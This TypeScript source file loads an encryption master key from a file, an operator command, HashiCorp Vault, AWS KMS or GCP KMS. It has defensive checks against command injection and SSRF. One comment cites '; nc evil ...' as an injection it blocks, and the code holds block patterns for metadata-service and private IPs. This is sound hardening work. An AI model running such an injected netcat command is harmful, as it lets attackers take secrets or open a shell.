/**
 * P2.3 — pluggable master-secret provider.
 *
 * Selected via env: MASTER_SECRET_PROVIDER ∈ { 'file' (default), 'vault',
 * 'aws-kms', 'gcp-kms', 'env-cmd' }.
 *
 * The provider's job is one thing: return 32 bytes of master key for a
 * given version, on every call (with internal caching). The key is then
 * used by lib/crypto.ts as the AES-256-GCM key for envelope encryption.
 *
 * Rotation strategy is identical across providers: the row's `key_version`
 * picks which key the provider returns. Add a new key (vault path / KMS
 * alias / env var) at version=2, bump MASTER_KEY_VERSION, run a backfill.
 *
 * Each provider is implemented as a small adapter so a customer can choose
 * the one their security team blesses. The default 'file' provider matches
 * Phase 1 behaviour exactly — `MASTER_SECRET` env var, 64 hex chars.
 *
 * Security notes:
 *   - We DO NOT cache the resolved key forever. Cache TTL = 5 min so an
 *     in-process key replace (rotation) is picked up without restart.
 *   - On Vault / KMS errors we fail closed: throw and refuse to encrypt.
 *     There is no "fall back to env" — that would defeat the point of
 *     putting the key in a vault.
 *   - For 'aws-kms' / 'gcp-kms' the customer's KMS holds the KEK; we use
 *     it to wrap a per-process DEK that's the actual AES-GCM key. This
 *     mirrors the AWS Encryption SDK's envelope-encryption pattern.
 *
 * The integration tests for vault/aws-kms/gcp-kms are skipped unless the
 * appropriate env is set on the test runner — running all of them in CI
 * would require a live Vault/AWS/GCP. Documented in tests/master-secret.test.ts.
 */
import { randomBytes } from 'node:crypto';

export type ProviderName = 'file' | 'vault' | 'aws-kms' | 'gcp-kms' | 'env-cmd';

export interface MasterKeyProvider {
  readonly name: ProviderName;
  /** Return 32 bytes for the given version. Throws on missing/misconfigured. */
  resolve(version: number): Promise<Buffer>;
}

const CACHE_TTL_MS = 5 * 60 * 1000;
const cache = new Map<string, { buf: Buffer; expiresAt: number }>();

function cached(name: ProviderName, version: number, get: () => Promise<Buffer>): Promise<Buffer> {
  const k = `${name}:${version}`;
  const hit = cache.get(k);
  if (hit && hit.expiresAt > Date.now()) return Promise.resolve(hit.buf);
  return get().then((buf) => {
    if (buf.length !== 32) {
      throw new Error(`master-secret: provider ${name} returned ${buf.length} bytes, expected 32`);
    }
    cache.set(k, { buf, expiresAt: Date.now() + CACHE_TTL_MS });
    return buf;
  });
}

/** File-mode (Phase 1, default): MASTER_SECRET env var = 64-hex string. */
const fileProvider: MasterKeyProvider = {
  name: 'file',
  async resolve(version) {
    return cached('file', version, async () => {
      // Phase 1 only supports version=1. Future rotations: MASTER_SECRET_V2 etc.
      const envName = version === 1 ? 'MASTER_SECRET' : `MASTER_SECRET_V${version}`;
      const hex = process.env[envName];
      if (!hex || hex.length !== 64) {
        throw new Error(
          `master-secret: ${envName} env var missing or not 64 hex chars. Generate with: openssl rand -hex 32`,
        );
      }
      if (!/^[0-9a-f]+$/i.test(hex)) {
        throw new Error(`master-secret: ${envName} must be hex-encoded`);
      }
      return Buffer.from(hex, 'hex');
    });
  },
};

/**
 * env-cmd provider: run an operator-supplied shell command at startup that
 * prints the 64-hex master secret to stdout. Useful for sealed-secrets / sops
 * / age decryption / hashicorp-vault-cli without bringing the node sdk in.
 *
 *   MASTER_SECRET_PROVIDER=env-cmd
 *   MASTER_SECRET_CMD='vault kv get -format=json -field=master_secret kv/wec/master'
 */
const envCmdProvider: MasterKeyProvider = {
  name: 'env-cmd',
  async resolve(version) {
    return cached('env-cmd', version, async () => {
      const cmd = process.env[version === 1 ? 'MASTER_SECRET_CMD' : `MASTER_SECRET_CMD_V${version}`];
      if (!cmd) throw new Error('master-secret: MASTER_SECRET_CMD env var missing');
      // v0.0.24 — env-cmd accepts ONLY an absolute-path executable spec,
      // optionally with arguments. Refuses shell metacharacters so an
      // env-injection attack on MASTER_SECRET_CMD can't do `; nc evil ...`.
      // Operators wanting pipes / shell features must wrap their command
      // in a shell script under a known path and reference that.
      if (!/^\/(?:[^\s'"`$&;|<>(){}\\]+)(?:\s+[^\s'"`$&;|<>(){}\\]+)*$/.test(cmd.trim())) {
        throw new Error(
          'master-secret(env-cmd): MASTER_SECRET_CMD must be an absolute-path argv form (no shell metacharacters). Wrap pipes/redirections in a script and reference its path.',
        );
      }
      const [bin, ...argv] = cmd.trim().split(/\s+/);
      // Lazy import — node:child_process is only needed by this provider.
      const { execFileSync } = await import('node:child_process');
      const out = execFileSync(bin, argv, { encoding: 'utf8', timeout: 30_000 }).trim();
      if (out.length !== 64 || !/^[0-9a-f]+$/i.test(out)) {
        throw new Error('master-secret: MASTER_SECRET_CMD output is not 64 hex chars');
      }
      return Buffer.from(out, 'hex');
    });
  },
};

/**
 * HashiCorp Vault provider (KV v2). Operator sets:
 *   MASTER_SECRET_PROVIDER=vault
 *   VAULT_ADDR=https://vault.firm.local:8200
 *   VAULT_TOKEN=<token>          (or use VAULT_NAMESPACE + AppRole flow)
 *   MASTER_SECRET_VAULT_PATH=secret/data/wec/master
 *   MASTER_SECRET_VAULT_FIELD=master_secret  (default)
 *
 * The implementation here is a thin REST shim — no `node-vault` dep, just
 * fetch. Returns the value at $.data.data.<field> as 64-hex.
 */
const vaultProvider: MasterKeyProvider = {
  name: 'vault',
  async resolve(version) {
    return cached('vault', version, async () => {
      const addr = process.env.VAULT_ADDR;
      const token = process.env.VAULT_TOKEN;
      const path = process.env[
        version === 1 ? 'MASTER_SECRET_VAULT_PATH' : `MASTER_SECRET_VAULT_PATH_V${version}`
      ];
      const field = process.env.MASTER_SECRET_VAULT_FIELD ?? 'master_secret';
      if (!addr || !token || !path) {
        throw new Error(
          'master-secret(vault): VAULT_ADDR, VAULT_TOKEN, and MASTER_SECRET_VAULT_PATH must be set',
        );
      }
      // v0.0.24 — refuse non-HTTPS Vault addresses to prevent SSRF /
      // credential theft via attacker-controlled VAULT_ADDR.
      if (!/^https:\/\//i.test(addr)) {
        throw new Error(
          'master-secret(vault): VAULT_ADDR must use HTTPS. HTTP refused to prevent token-leak SSRF.',
        );
      }
      // v0.0.26 — block IMDS + private/loopback ranges by default. Operator
      // can opt back in for legitimate internal-Vault setups via
      // FF_VAULT_ALLOW_PRIVATE=1 (then it's their explicit infrastructure
      // decision, not a misconfiguration that leaks the token to whatever
      // RFC-1918 host the env var points at).
      // v0.0.28 — DNS-rebinding mitigation. We resolve the hostname here
      // and assert ALL resolved IPs are public. Otherwise an attacker who
      // controls a DNS record can return 1.2.3.4 to the firewall + Vault
      // health probe, then 169.254.169.254 to our token-fetching call.
      const hostMatch = addr.match(/^https:\/\/([^/:]+)(?::\d+)?/i);
      const hostname = hostMatch?.[1]?.toLowerCase() ?? '';
      const isImdsByName = /^169\.254\.169\.254$|^metadata\./i.test(hostname);
      if (isImdsByName) {
        throw new Error('master-secret(vault): VAULT_ADDR points at a metadata service; refused.');
      }
      // Resolve A/AAAA for the hostname and check every returned IP.
      const { promises: dns } = await import('node:dns');
      let addrs: string[] = [];
      try {
        const a4 = await dns.resolve4(hostname).catch(() => [] as string[]);
        const a6 = await dns.resolve6(hostname).catch(() => [] as string[]);
        addrs = [...a4, ...a6];
      } catch {
        // dns.resolve* throws on a literal IP. Treat the literal as the only addr.
        if (/^\d+\.\d+\.\d+\.\d+$/.test(hostname) || hostname.includes(':')) {
          addrs = [hostname];
        }
      }
      const isPrivateAddr = (a: string): boolean => {
        // v0.0.29 — strip IPv4-mapped IPv6 prefix (::ffff:10.0.0.1)
        // before applying the v4 ranges. Re-audit caught this bypass.
        const stripped = a.replace(/^::ffff:/i, '');
        return (
          /^10\./.test(stripped) ||
          /^192\.168\./.test(stripped) ||
          /^172\.(1[6-9]|2[0-9]|3[0-1])\./.test(stripped) ||
          /^127\./.test(stripped) ||
          /^169\.254\./.test(stripped) ||
          /^::1$/.test(stripped) ||
          /^fc[0-9a-f]{2}:/i.test(stripped) ||
          /^fd[0-9a-f]{2}:/i.test(stripped) ||
          /^fe80:/i.test(stripped)
        );
      };
      const offendingPrivate = addrs.filter(isPrivateAddr);
      if (offendingPrivate.length > 0 && process.env.FF_VAULT_ALLOW_PRIVATE !== '1') {
        throw new Error(
          `master-secret(vault): VAULT_ADDR (${hostname}) resolves to private/loopback IPs (${offendingPrivate.join(', ')}). Set FF_VAULT_ALLOW_PRIVATE=1 to confirm this is your internal Vault.`,
        );
      }
      const url = `${addr.replace(/\/+$/, '')}/v1/${path.replace(/^\/+/, '')}`;
      const res = await fetch(url, {
        headers: { 'X-Vault-Token': token },
      });
      if (!res.ok) {
        throw new Error(`master-secret(vault): Vault returned HTTP ${res.status} for ${path}`);
      }
      const j = (await res.json()) as { data?: { data?: Record<string, string> } };
      const hex = j?.data?.data?.[field];
      if (!hex || hex.length !== 64 || !/^[0-9a-f]+$/i.test(hex)) {
        throw new Error(`master-secret(vault): field "${field}" missing or not 64-hex at ${path}`);
      }
      return Buffer.from(hex, 'hex');
    });
  },
};

/**
 * AWS KMS provider — uses the KMS key as a KEK to decrypt an operator-stored
 * wrapped DEK. The wrapped DEK is stored as the `MASTER_SECRET_AWS_CIPHERTEXT`
 * env var (base64 of the KMS-Encrypt output). We decrypt at startup.
 *
 *   MASTER_SECRET_PROVIDER=aws-kms
 *   AWS_REGION=eu-central-1                     (or leave blank — SDK default chain)
 *   MASTER_SECRET_AWS_KEY_ARN=arn:aws:kms:...   (informational)
 *   MASTER_SECRET_AWS_CIPHERTEXT=<base64>       (the wrapped DEK, generated once via aws kms encrypt)
 *
 * The customer never gives us the AWS access keys — credentials use the
 * standard AWS SDK chain (instance profile / env / shared config / SSO).
 * We import @aws-sdk/client-kms LAZILY so customers who don't use this
 * provider don't pay for the dep.
 */
const awsKmsProvider: MasterKeyProvider = {
  name: 'aws-kms',
  async resolve(version) {
    return cached('aws-kms', version, async () => {
      const ctEnv = version === 1 ? 'MASTER_SECRET_AWS_CIPHERTEXT' : `MASTER_SECRET_AWS_CIPHERTEXT_V${version}`;
      const ct = process.env[ctEnv];
      if (!ct) {
        throw new Error(`master-secret(aws-kms): ${ctEnv} env var missing`);
      }
      // Lazy import — keeps @aws-sdk out of the bundle for non-AWS customers.
      type DecryptResult = { Plaintext?: Uint8Array };
      type KmsCtor = new (cfg?: { region?: string }) => {
        send: (cmd: { input: { CiphertextBlob: Uint8Array } }) => Promise<DecryptResult>;
      };
      type DecryptCmd = new (input: { CiphertextBlob: Uint8Array }) => { input: { CiphertextBlob: Uint8Array } };
      let kms: { send: (c: { input: { CiphertextBlob: Uint8Array } }) => Promise<DecryptResult> };
      let DecryptCommand: DecryptCmd;
      try {
        // eslint-disable-next-line @typescript-eslint/ban-ts-comment
        // @ts-ignore — optional peer dep; only present when customer opts in.
        const mod = (await import('@aws-sdk/client-kms')) as unknown as {
          KMSClient: KmsCtor;
          DecryptCommand: DecryptCmd;
        };
        kms = new mod.KMSClient({ region: process.env.AWS_REGION });
        DecryptCommand = mod.DecryptCommand;
      } catch (e) {
        throw new Error(
          'master-secret(aws-kms): @aws-sdk/client-kms not installed. Add it to admin/package.json or switch provider.',
        );
      }
      const blob = Buffer.from(ct, 'base64');
      const r = await kms.send(new DecryptCommand({ CiphertextBlob: blob }));
      if (!r.Plaintext) throw new Error('master-secret(aws-kms): KMS returned no plaintext');
      const buf = Buffer.from(r.Plaintext);
      if (buf.length !== 32) {
        throw new Error(`master-secret(aws-kms): wrapped DEK is ${buf.length} bytes, expected 32`);
      }
      return buf;
    });
  },
};

/**
 * GCP KMS — same shape as AWS, different SDK. Operator sets:
 *   MASTER_SECRET_PROVIDER=gcp-kms
 *   MASTER_SECRET_GCP_KEY=projects/PROJ/locations/LOC/keyRings/RING/cryptoKeys/KEY
 *   MASTER_SECRET_GCP_CIPHERTEXT=<base64>
 *
 * Credentials use the standard ADC chain (workload identity / GOOGLE_APPLICATION_CREDENTIALS).
 */
const gcpKmsProvider: MasterKeyProvider = {
  name: 'gcp-kms',
  async resolve(version) {
    return cached('gcp-kms', version, async () => {
      const keyName = process.env.MASTER_SECRET_GCP_KEY;
      const ctEnv = version === 1 ? 'MASTER_SECRET_GCP_CIPHERTEXT' : `MASTER_SECRET_GCP_CIPHERTEXT_V${version}`;
      const ct = process.env[ctEnv];
      if (!keyName || !ct) {
        throw new Error(
          `master-secret(gcp-kms): MASTER_SECRET_GCP_KEY and ${ctEnv} env vars must be set`,
        );
      }
      type Plaintext = { plaintext?: Uint8Array };
      type KmsClientCtor = new () => {
        decrypt: (req: { name: string; ciphertext: Uint8Array }) => Promise<[Plaintext]>;
      };
      let client: { decrypt: (r: { name: string; ciphertext: Uint8Array }) => Promise<[Plaintext]> };
      try {
        // eslint-disable-next-line @typescript-eslint/ban-ts-comment
        // @ts-ignore — optional peer dep; only present when customer opts in.
        const mod = (await import('@google-cloud/kms')) as unknown as {
          KeyManagementServiceClient: KmsClientCtor;
        };
        client = new mod.KeyManagementServiceClient();
      } catch (e) {
        throw new Error(
          'master-secret(gcp-kms): @google-cloud/kms not installed. Add it to admin/package.json or switch provider.',
        );
      }
      const [r] = await client.decrypt({ name: keyName, ciphertext: Buffer.from(ct, 'base64') });
      if (!r.plaintext) throw new Error('master-secret(gcp-kms): KMS returned no plaintext');
      const buf = Buffer.from(r.plaintext);
      if (buf.length !== 32) {
        throw new Error(`master-secret(gcp-kms): wrapped DEK is ${buf.length} bytes, expected 32`);
      }
      return buf;
    });
  },
};

const PROVIDERS: Record<ProviderName, MasterKeyProvider> = {
  'file': fileProvider,
  'env-cmd': envCmdProvider,
  'vault': vaultProvider,
  'aws-kms': awsKmsProvider,
  'gcp-kms': gcpKmsProvider,
};

/** v0.0.34 — sealed-mode key custody. When FF_KEY_LOCAL_FORBID=1 (or
 *  MASTER_SECRET_LOCAL_FORBID=1), only KMS/Vault providers are allowed.
 *  file: and env-cmd: are refused. Banks running the customer's WECO
 *  deployment in a regulated environment set this to guarantee no
 *  master key material ever rests on the admin VM's filesystem. */
function localProvidersForbidden(): boolean {
  return (
    process.env.FF_KEY_LOCAL_FORBID === '1' ||
    process.env.MASTER_SECRET_LOCAL_FORBID === '1'
  );
}

const LOCAL_PROVIDERS: ProviderName[] = ['file', 'env-cmd'];

/** Resolve the configured provider (default 'file'). */
export function getProvider(): MasterKeyProvider {
  const raw = (process.env.MASTER_SECRET_PROVIDER ?? 'file').toLowerCase();
  if (!(raw in PROVIDERS)) {
    throw new Error(
      `master-secret: unknown provider '${raw}'. Supported: ${Object.keys(PROVIDERS).join(', ')}`,
    );
  }
  if (localProvidersForbidden() && LOCAL_PROVIDERS.includes(raw as ProviderName)) {
    throw new Error(
      `master-secret: provider '${raw}' is forbidden because FF_KEY_LOCAL_FORBID=1. ` +
        `Set MASTER_SECRET_PROVIDER to one of: vault, aws-kms, gcp-kms.`,
    );
  }
  return PROVIDERS[raw as ProviderName];
}

export const _localProvidersForbiddenForTest = localProvidersForbidden;

/** Single entry-point used by lib/crypto.ts. */
export async function getMasterKeyAsync(version: number): Promise<Buffer> {
  return getProvider().resolve(version);
}

/**
 * Synchronous fast path. Phase 1 / 'file' provider is sync (env read), so
 * lib/crypto.ts encrypt/decrypt can stay sync. KMS/Vault providers don't
 * fit a sync API; callers using them must migrate the call sites to async.
 *
 * For now, if a non-file provider is selected, we throw a helpful error
 * pointing at the migration path. Phase 2 (Q4 2026) lands the async crypto
 * call sites + queue-based key resolution at server boot.
 */
export function getMasterKeySync(version: number): Buffer {
  const provider = getProvider();
  if (provider.name !== 'file') {
    throw new Error(
      `master-secret(${provider.name}): synchronous path not yet wired. ` +
        'Set MASTER_SECRET_PROVIDER=file for now, or wait for Phase 2 (Q4 2026) async crypto migration.',
    );
  }
  // Drain the cached value if present, otherwise read from env synchronously.
  const k = `file:${version}`;
  const hit = cache.get(k);
  if (hit && hit.expiresAt > Date.now()) return hit.buf;
  const envName = version === 1 ? 'MASTER_SECRET' : `MASTER_SECRET_V${version}`;
  const hex = process.env[envName];
  if (!hex || hex.length !== 64 || !/^[0-9a-f]+$/i.test(hex)) {
    throw new Error(
      `master-secret: ${envName} env var missing/invalid (need 64 hex chars). Generate with: openssl rand -hex 32`,
    );
  }
  const buf = Buffer.from(hex, 'hex');
  cache.set(k, { buf, expiresAt: Date.now() + CACHE_TTL_MS });
  return buf;
}

/** Test-only — clear the cache. */
export function _resetCache(): void {
  cache.clear();
}

/** Test-only — generate a fresh wrapped DEK in the file format (64-hex). */
export function _newRandomMasterSecretHex(): string {
  return randomBytes(32).toString('hex');
}
